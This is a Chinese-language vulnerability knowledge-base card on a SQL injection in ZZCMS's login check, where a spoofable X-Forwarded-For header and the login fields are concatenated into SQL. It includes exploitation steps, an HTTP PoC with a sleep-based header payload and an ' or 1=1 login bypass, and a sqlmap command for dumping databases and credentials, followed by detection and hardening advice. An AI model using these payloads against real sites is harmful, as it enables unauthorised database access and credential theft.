---
id: web-generic-sqli-zzcms-logincheck-getip-xff-update-injection
title: ZZCMS 登录校验 SQL 注入：getip() 信任 X-Forwarded-For 拼进 UPDATE loginip，用户名/密码也直拼，sqlmap 拖库取数据库口令
type: scenario
domain: web
path: web/generic/sqli
technique: zzcms-logincheck-getip-xff-update-sqli
tags:
- php
- cms
- zzcms
- sqli
- http-header
- x-forwarded-for
- update
- credential-dump
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1264
  verified_at: '2026-12-14T18:20:04+08:00'
  notes: '已对照原文核对：logincheck.php 第 84 行 SELECT 直拼、getip() 依次信任 HTTP_CLIENT_IP/XFF/REMOTE_ADDR、UPDATE loginip 拼接 sink、sqlmap 请求 X-Forwarded-For: 127.0.0.1* 均一致；原文未展示 sqlmap 输出且未标注版本，confidence medium 与 clear 版本处理合理'
url: /docs/web/generic/sqli/web-generic-sqli-zzcms-logincheck-getip-xff-update-injection/
draft: false
kb_aliases:
- ZZCMS 登录注入
- getip SQL 注入
- X-Forwarded-For 注入
- logincheck.php 注入
- 登录接口拖库
- HTTP_CLIENT_IP 注入
---

## 一句话结论

ZZCMS 的 `user/logincheck.php` 登录校验把 `username`/`password` 直接拼进 `SELECT`，登录成功后执行 `UPDATE cms_user SET loginip = '".getip()."'`，而 `getip()` 按顺序无条件信任 `HTTP_CLIENT_IP`、`HTTP_X_FORWARDED_FOR` 请求头并原样返回；攻击者在 `X-Forwarded-For` 中注入（原文用 sqlmap 以 `127.0.0.1*` 标记注入点）即可读出数据库信息，配合登录字段注入可拖出管理员/数据库凭据。

## 原理

- **登录 SELECT 注入**：`user/logincheck.php` 约 84 行为
  `$sql="select * from cms_user where username='".$username."' and password='".$password."' ";`
  `$username`、`$password` 来自登录表单，未做转义即拼接；用 `' or 1=1-- -` 之类可改变查询结果、绕过登录判断。
- **getip() 盲信请求头**：同文件的 `getip()` 依次检查 `HTTP_CLIENT_IP`、`HTTP_X_FORWARDED_FOR`、`REMOTE_ADDR`，只做 `strcasecmp(..., "unknown")` 比较，不校验 IP 格式，直接返回头值。即 `X-Forwarded-For: <任意字符串>` 会被完整返回。
- **UPDATE 注入 sink**：登录查询返回记录后进入更新分支，执行
  `query("UPDATE cms_user SET loginip = '".getip()."' WHERE username='".$username."'");`
  `getip()` 返回值未转义就放进单引号字符串，攻击者用 `127.0.0.1' and sleep(5)-- -` 即可闭合并注入；同一分支里的 `username` 也被拼进多条 `UPDATE`（`showlogintime`、`showloginip`、`logins`、`loginip`），同样可注入。
- **为什么成立**：开发者把“客户端 IP”当作系统生成的元数据信任，只在前端/登录参数上做防护，忽略了 `X-Forwarded-For`/`Client-IP` 同样是用户输入；底层查询封装又是字符串拼接而非参数化。SQL 注入本身可读全库（管理员哈希、会员数据、配置表），原文据此获得安装向导重装所需的数据库连接信息。
- **可达性**：UPDATE 位于“SELECT 返回记录”的分支；攻击者可用登录字段注入 `' or 1=1-- -` 强制 SELECT 命中一行，再让 XFF 注入在 UPDATE 中执行；若使用有效账号则直接进入该分支。原文 sqlmap 请求文件中的 `X-Forwarded-For: 127.0.0.1*` 即标记该头为注入点。

## 触发条件

- 目标使用同款 `logincheck.php`（原文安装页面标识为 ZZCMS 产品招商版；原文未标注具体版本），`getip()` 信任 `HTTP_CLIENT_IP`/`X-Forwarded-For` 且不做格式校验。
- 登录接口可从外部访问；数据库为 MySQL，报错/布尔/时间差异至少一种可观察。
- 目标未被前置代理丢弃/改写 `X-Forwarded-For`（直连时完全可控）。
- 若要进入 UPDATE 分支：登录 SELECT 能返回记录（有效账号或登录字段注入强制命中）。

## 利用步骤

1. 访问登录页并抓取 `POST /user/logincheck.php` 请求。
2. 先试登录字段注入：`username=' or 1=1-- -`（配合任意 password）观察登录/响应差异。
3. 用 sqlmap 加载该请求文件，在 `X-Forwarded-For: 127.0.0.1*` 中用 `*` 标记注入点，跑库名、表名、`cms_user` 管理员哈希及数据库账号信息。
4. 若 UPDATE 分支需要登录成功，构造能让 SELECT 命中的 username/password 注入或使用已获得的有效账号。
5. 用拖出的数据库连接信息（如 root 口令）继续后续利用（原文用于安装向导重装写配置 getshell，见关联卡）。

## PoC

```http
POST /user/logincheck.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
X-Forwarded-For: 127.0.0.1' and sleep(5)-- -

username=' or 1=1-- -&password=x
```

```bash
# 将上述请求保存为 req.txt，X-Forwarded-For 的值用 * 标记注入点后交给 sqlmap
# X-Forwarded-For: 127.0.0.1*
sqlmap -r req.txt --batch --dbs
```

说明：原文给出 logincheck.php 的 SELECT 与 `getip()` 源码、sqlmap 请求文件（X-Forwarded-For 带 `*`），并称“可用 sqlmap 跑出数据库信息”，随后用得到的数据库账号完成安装向导；原文未展示 sqlmap 输出截图，PoC 为按源码与请求文件整理，未复跑。

## 变体与关联

- 变体：`HTTP_CLIENT_IP` 优先于 `X-Forwarded-For`，若目标存在该头可改用 `Client-IP`；`REMOTE_ADDR` 分支不可伪造。
- 变体：登录字段注入可直接绕过密码校验（`' or 1=1-- -`），不依赖 XFF。
- 关联：[[web-generic-sqli-http-header-injection]]（请求头作为 SQL 注入点的通用模式）；[[web-generic-sqli-xff-admin-login-log-insert-timeblind]]（另一 CMS 的 getIp 信任 XFF 写登录日志 INSERT 时间盲注，sink 不同）；[[web-generic-sqli-jizhicms-message-getip-cdn-src-ip-insert]]（GetIP 信任 CDN-SRC-IP 的 INSERT 注入）；[[web-php-rce-zzcms-install-step-lock-bypass-extract-config-code-injection]]（同文用本注入获得的数据库口令完成重装 getshell）。
- 边界：`getip()` 加了 `filter_var`/正则校验、查询改为参数化、或代理强制覆盖 `X-Forwarded-For` 时失效。

## 检测与防御

- 检测：`X-Forwarded-For`/`Client-IP` 头出现单引号、`and`、`sleep(`、`select`、注释符；登录请求 username/password 含 SQL 关键字；数据库错误日志出现由头值触发的语法错误；同一来源对登录接口高频探测。
- 防御：所有 SQL 使用预处理参数绑定，登录字段与请求头一视同仁；`getip()` 用 `filter_var(..., FILTER_VALIDATE_IP)` 校验并只取可信代理链中的地址；生产关闭数据库错误回显；WAF 覆盖请求头检查。
- 加固：登录失败日志与限速、管理员表口令哈希强算法、数据库账号最小权限（禁止 FILE/读 mysql 库）。
